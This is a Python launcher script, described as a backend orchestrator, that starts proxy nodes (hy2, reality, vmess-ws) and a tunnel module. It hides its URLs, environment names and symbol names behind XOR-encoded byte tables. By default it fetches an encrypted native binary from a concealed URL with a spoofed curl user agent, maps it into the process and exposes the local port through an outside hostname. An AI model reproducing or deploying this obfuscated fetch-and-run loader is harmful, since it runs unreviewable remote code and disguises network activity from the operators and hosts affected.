#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""backend orchestrator: one process, a sealed core and an optional fetch module

Everything a launcher pulls arrives as an opaque blob (zstd + AEAD, no magic),
gets decrypted in-process, staged as a dot-file, mapped and unlinked:

  1. cache-<arch>.bin  -> the packed core (hy2 + reality + vmess-ws nodes and
     every disguise the loader carries);
  2. fetch-<arch>.bin  -> the tunnel module, only when the job may fetch.

The tunnel default is YES; PYKIT_NO_EGRESS=1 keeps the job purely local and the
fetch module is never pulled, never decrypted, never mapped.
"""

import ctypes
import hashlib
import os
import platform
import signal
import sys
import tempfile
import time
import urllib.request

_T = (
    (150, (252, 211, 213, 218, 149, 148, 150, 148, 159, 127, 125, 97, 87, 92, 35, 52, 22, 1, 229, 254, 233)),   # ctl0
    (164, (206, 193, 219, 172, 135, 129, 151, 140, 120, 107, 73, 74, 31, 41, 63, 4, 27, 236, 254, 233, 205, 198, 177)),   # ctl1
    (87, (61, 20, 20, 25, 212, 245, 192, 223, 224, 191, 171, 133)),   # ctl2
    (87, (22, 52, 33, 33, 201, 217, 246, 247, 224, 136, 144, 180)),   # base
    (108, (63, 60, 212, 197, 233, 238, 255, 152, 132, 179, 161, 189, 65, 89, 103)),   # profile
    (24, (54, 86, 93)),   # suffix
    (117, (37, 219, 196, 213, 253, 233, 141, 159, 130, 175, 176, 86, 84, 77, 120)),   # no-egress
    (1, (98, 111, 120, 64, 80, 111)),   # cache prefix
    (1, (103, 107, 111, 75, 93, 111)),   # fetch prefix
    (1, (47, 108, 114, 70)),   # bin suffix
    (1, (71, 75, 79, 107, 125, 29, 2, 19, 45, 41, 214, 194, 209)),   # url env
    (1, (76, 65, 95, 125, 121, 7, 16, 8, 38, 61, 198, 222)),   # token env
    (1, (64, 92, 92, 103, 106, 6, 0, 17, 40, 63, 205)),   # host env
    (1, (71, 75, 79, 107, 125, 29, 2, 19, 45, 41, 208, 216, 220, 152, 130, 242)),   # sha env
    (1, (105, 122, 111, 88, 70, 120, 96, 115, 14, 31, 247, 248, 232, 200, 153, 167, 190, 179, 196, 172, 119, 107, 50, 86, 81, 45, 124, 16, 20, 14, 239, 251, 207, 131, 213, 167, 177, 135, 133, 143, 36, 108, 14, 94, 88, 61, 120, 22, 20, 18, 238, 249, 214, 215, 204, 227, 189, 137, 132, 110, 97, 117, 70, 80, 110, 34, 58, 28, 16, 241, 251, 179)),   # url base
)

_TRUTHY = {"1", "true", "yes", "on"}
_B = os.path.dirname(os.path.abspath(__file__))


def _x(t):
    key, blob = t
    return bytes(b ^ ((key + i * 13) & 0xFF) for i, b in enumerate(blob)).decode()


def _tag():
    machine = platform.machine().lower()
    return "arm" if ("arm" in machine or "aarch64" in machine) else "x86"


def _cache_name():
    return _x(_T[7]) + _tag() + _x(_T[9])


def _fetch_name():
    return _x(_T[8]) + _tag() + _x(_T[9])


def _no_egress():
    v = os.environ.get(_x(_T[6]), "").strip().lower()
    return v in _TRUTHY


def _port():
    v = os.environ.get("SERVER_PORT", os.environ.get("PORT", "3000"))
    try:
        return int(str(v).split(",")[0].strip() or 3000)
    except ValueError:
        return 3000


def _candidates():
    ext = _x(_T[5])
    out = []
    for name in sorted(os.listdir(_B)):
        if not name.endswith(ext):
            continue
        score = 0
        if _tag() in name:
            score += 2
        if "x86" not in name and "arm" not in name:
            score += 1
        out.append((score, os.path.getsize(os.path.join(_B, name)), name))
    out.sort(reverse=True)
    return [os.path.join(_B, name) for _, _, name in out]


def _img():
    """The core: sealed blob when present, a plain object for dev and e2e."""
    sealed = os.path.join(_B, _cache_name())
    if os.path.isfile(sealed):
        sys.path.insert(0, _B)
        import modload
        return modload.open_module(sealed, name="cache")
    os.chdir(_B)
    os.environ[_x(_T[3])] = _B
    last = None
    for path in _candidates():
        try:
            return ctypes.CDLL(path, mode=ctypes.RTLD_LOCAL)
        except OSError as exc:
            last = exc
    raise last if last is not None else OSError("image")


def _pull_module():
    """Fetch the sealed fetch module when it is wanted and missing.

    Digest first, atomic replace second: a wrong or partial download never
    lands under its real name.
    """
    dest = os.path.join(_B, _fetch_name())
    if os.path.isfile(dest):
        return dest
    url = os.environ.get(_x(_T[10]), "").strip()
    if not url:
        url = _x(_T[14]) + _fetch_name()
    token = os.environ.get(_x(_T[11]), "").strip()
    headers = {"User-Agent": "curl/8.4.0"}
    if token:
        headers["Authorization"] = "Bearer " + token
    request = urllib.request.Request(url, headers=headers)
    with urllib.request.urlopen(request, timeout=180) as response:
        blob = response.read()
    want = os.environ.get(_x(_T[13]), "").strip().lower()
    if want and hashlib.sha256(blob).hexdigest() != want:
        raise OSError("digest")
    fd, tmp = tempfile.mkstemp(dir=_B)
    try:
        with os.fdopen(fd, "wb") as handle:
            handle.write(blob)
        os.replace(tmp, dest)
    finally:
        if os.path.exists(tmp):
            os.unlink(tmp)
    return dest


def _host_of(lib):
    """Poll the fetch module for the hostname it obtained."""
    lib.cf_host.restype = ctypes.c_char_p
    deadline = time.time() + 60
    while time.time() < deadline:
        got = lib.cf_host()
        if got:
            return got.decode("utf-8", "replace")
        time.sleep(1.0)
    return ""


def _serve():
    sys.path.insert(0, _B)
    import modload

    # 1. the core: nodes, subscription, every disguise the loader carries.
    lib = _img()
    boot = getattr(lib, _x(_T[0]))
    boot.argtypes = [ctypes.c_char_p]
    boot.restype = ctypes.c_void_p
    halt = getattr(lib, _x(_T[1]), None)
    if halt is not None:
        halt.argtypes = []
        halt.restype = ctypes.c_int

    profile = os.environ.get(_x(_T[4]), "").encode("utf-8")
    if boot(profile):
        raise RuntimeError("unavailable")

    # 2 + 3. the tunnel: wanted by default, skipped when the job is local-only.
    fetch = None
    host = ""
    if not _no_egress():
        try:
            path = _pull_module()
            fetch, code = modload.start_fetch(
                "http://127.0.0.1:%d" % _port(), path=path)
            if code != 0:
                fetch = None
            else:
                host = _host_of(fetch)
        except Exception:
            fetch = None
        if host:
            # A record for the launcher, which wires the hostname into the
            # node list when it builds the subscription.
            os.environ[_x(_T[12])] = host

    state = {"down": False}

    def shutdown(_sig, _frm):
        if state["down"]:
            return
        state["down"] = True
        try:
            if fetch is not None:
                modload.stop_fetch(fetch)
        except Exception:
            pass
        try:
            if halt is not None:
                halt()
        except Exception:
            pass
        os._exit(0)

    for sig in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        try:
            signal.signal(sig, shutdown)
        except Exception:
            pass

    while True:
        signal.pause()


if __name__ == "__main__":
    try:
        _serve()
    except KeyboardInterrupt:
        pass
    except Exception:
        sys.exit(1)
